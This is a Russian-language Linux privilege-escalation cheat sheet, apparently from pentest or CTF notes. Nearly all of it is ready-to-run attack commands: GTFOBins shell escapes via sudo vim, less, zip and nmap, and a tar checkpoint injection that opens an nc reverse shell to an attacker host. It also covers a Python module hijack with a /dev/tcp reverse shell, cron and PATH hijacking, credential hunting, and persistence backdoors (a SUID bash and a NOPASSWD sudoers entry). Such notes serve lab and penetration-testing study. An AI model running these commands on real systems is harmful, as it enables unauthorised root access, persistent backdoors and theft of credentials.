[← назад](README.md)

# Linux Privilege Escalation

## Автоматический энум
```bash
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```
Таргетированный запуск по конкретным секциям (быстрее, меньше шума в
выводе, если известно, что именно искать):
```bash
./linpeas.sh -o system_information,container,cloud,procs_crons_timers_srvcs_sockets,users_information,software_information,interesting_perms_files,interesting_files,api_keys_regex
```

## Ручные проверки

sudo-права:
```bash
sudo -l
```
Если разрешён редактор/интерпретатор без ограничений — смотреть
[GTFOBins](https://gtfobins.github.io/) под конкретный бинарник. Примеры из
практики:
```bash
sudo vim
# внутри:
:!bash

sudo less /etc/profile
# !/bin/bash   (escape внутри pager'а)

sudo less /etc/shadow
# тот же escape (!/bin/bash) даёт root-шелл; работает при наличии sudo
# на less — для чтения shadow напрямую даже escape не обязателен,
# достаточно `sudo less /etc/shadow`

nmap --interactive
# внутри:
!sh
```
Каждый найденный бинарник — проверять в GTFOBins на известный способ
эскалации через SUID. Условие во всех этих случаях одинаковое: нужны либо
`sudo`-права на конкретный бинарник (`sudo -l`), либо SUID-бит на нём (см.
ниже), и сам бинарник должен иметь известный shell-escape в GTFOBins.

GNU `tar` через `--checkpoint-action` — если разрешён `sudo tar` (или `tar`
запускается с root через cron/скрипт из контролируемого атакующим
каталога):
```bash
echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1| nc <attacker-ip> <port> >/tmp/f" > shell.sh
echo "" > "--checkpoint-action=exec=sh shell.sh"
echo "" > --checkpoint=1
# sudo tar -c *   (аргумент создания архива подхватит файлы с "--" как опции tar)
```

GNU `zip` через `--unzip-command` (если разрешён `sudo zip`):
```bash
sudo zip 1.zip /etc/hosts -T --unzip-command="sh -c /bin/bash"
```
`-T` заставляет zip протестировать архив указанной "unzip"-командой сразу
после создания — в неё подставляется произвольная команда.

`vim`, собранный с поддержкой Python (если `sudo vim` или SUID на нём):
```bash
./vim -c ':py3 import os; os.setuid(0); os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'
```
Эквивалент классического `:!bash`, но через Python API — `os.setuid(0)`
отработает, только если vim уже выполняется с эффективным root (через
sudo/SUID), просто даёт более стабильный интерактивный shell.

SUID/SGID бинарники:
```bash
find / -perm -4000 -type f 2>/dev/null
find / -type f \( -perm -4000 -o -perm -2000 \) -exec ls -la {} + 2>/dev/null
```

## Capabilities (альтернатива SUID)
```bash
getcap -r / 2>/dev/null
```
Linux capabilities дают бинарнику конкретную привилегию (например,
`cap_setuid+ep`) без полного SUID-бита — так же проверяется по GTFOBins
(раздел Capabilities) под найденный бинарник и capability.

## Writable-файлы, cron, PATH
```bash
find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
cat /etc/crontab
```
Если в `/etc/crontab`/`cron.d` обнаружен job, запускающий скрипт, в
который можно писать (или сам скрипт запускается относительным путём, и
можно подложить свою версию раньше в `$PATH`) — это прямой privesc до
пользователя, от которого выполняется cron:
```bash
chmod 777 backup.sh   # если скрипт принадлежит привилегированному юзеру,
                       # но доступен на запись — дописать в него reverse shell
export PATH=/tmp:$PATH
echo $PATH             # проверить, что /tmp теперь ищется первым — если
                        # cron/скрипт вызывает команды без полного пути
                        # (например просто `cp`, а не `/bin/cp`), можно
                        # подложить свой исполняемый файл с тем же именем в /tmp
```

## Закрепление после получения root (не privesc сам по себе)
Эти шаги применяются **после** того, как root уже получен — чтобы не
терять доступ при потере текущей сессии/шелла:
```bash
chmod u+s /bin/bash                                  # SUID-бэкдор: bash -p даст root-шелл обратно
echo "deku ALL=NOPASSWD: ALL" >> /etc/sudoers         # добавить беспарольный sudo текущему юзеру
```
Делать это нужно только при наличии уже root-доступа и только в рамках
разрешённого теста/лабы — это persistence, а не способ получить
привилегии впервые.

## Перехват через перезаписываемые Python-модули/PATH
Если непривилегированный скрипт запускается от имени другого пользователя
через `sudo -u <user> python3 <script>` и в PATH можно подложить свой модуль
(например, `shutil.py`, который импортируется этим скриптом) —
подмена модуля даёт code execution от имени целевого юзера:
```bash
echo "import os;os.system(\"bash -c 'bash -i >& /dev/tcp/<ip>/<port> 0>&1'\")" > /usr/lib/python3.8/shutil.py
```

## Python os.setuid (если процесс/бинарник даёт запуск python с root)
```python
import os
os.setuid(0)
os.system('whoami')
os.system('sh')
```

## Password/key hunting
```bash
cat ~/.bash_history
find / -iname "*.txt" -o -iname "*config*" -o -iname 's3cr3t' 2>/dev/null | grep -vi proc
cat /etc/crontab; ls -la /etc/cron.d/
```

## Доп. материалы
- [GTFOBins](https://gtfobins.github.io/) — основной справочник по
  privesc/escape через конкретные бинарники (sudo/SUID/capabilities).
- [Linux Privilege Escalation — Python](https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/python-privilege-escalation) —
  подробнее про векторы через Python (библиотечный hijack, `os.setuid`,
  запуск от root и т.п.).
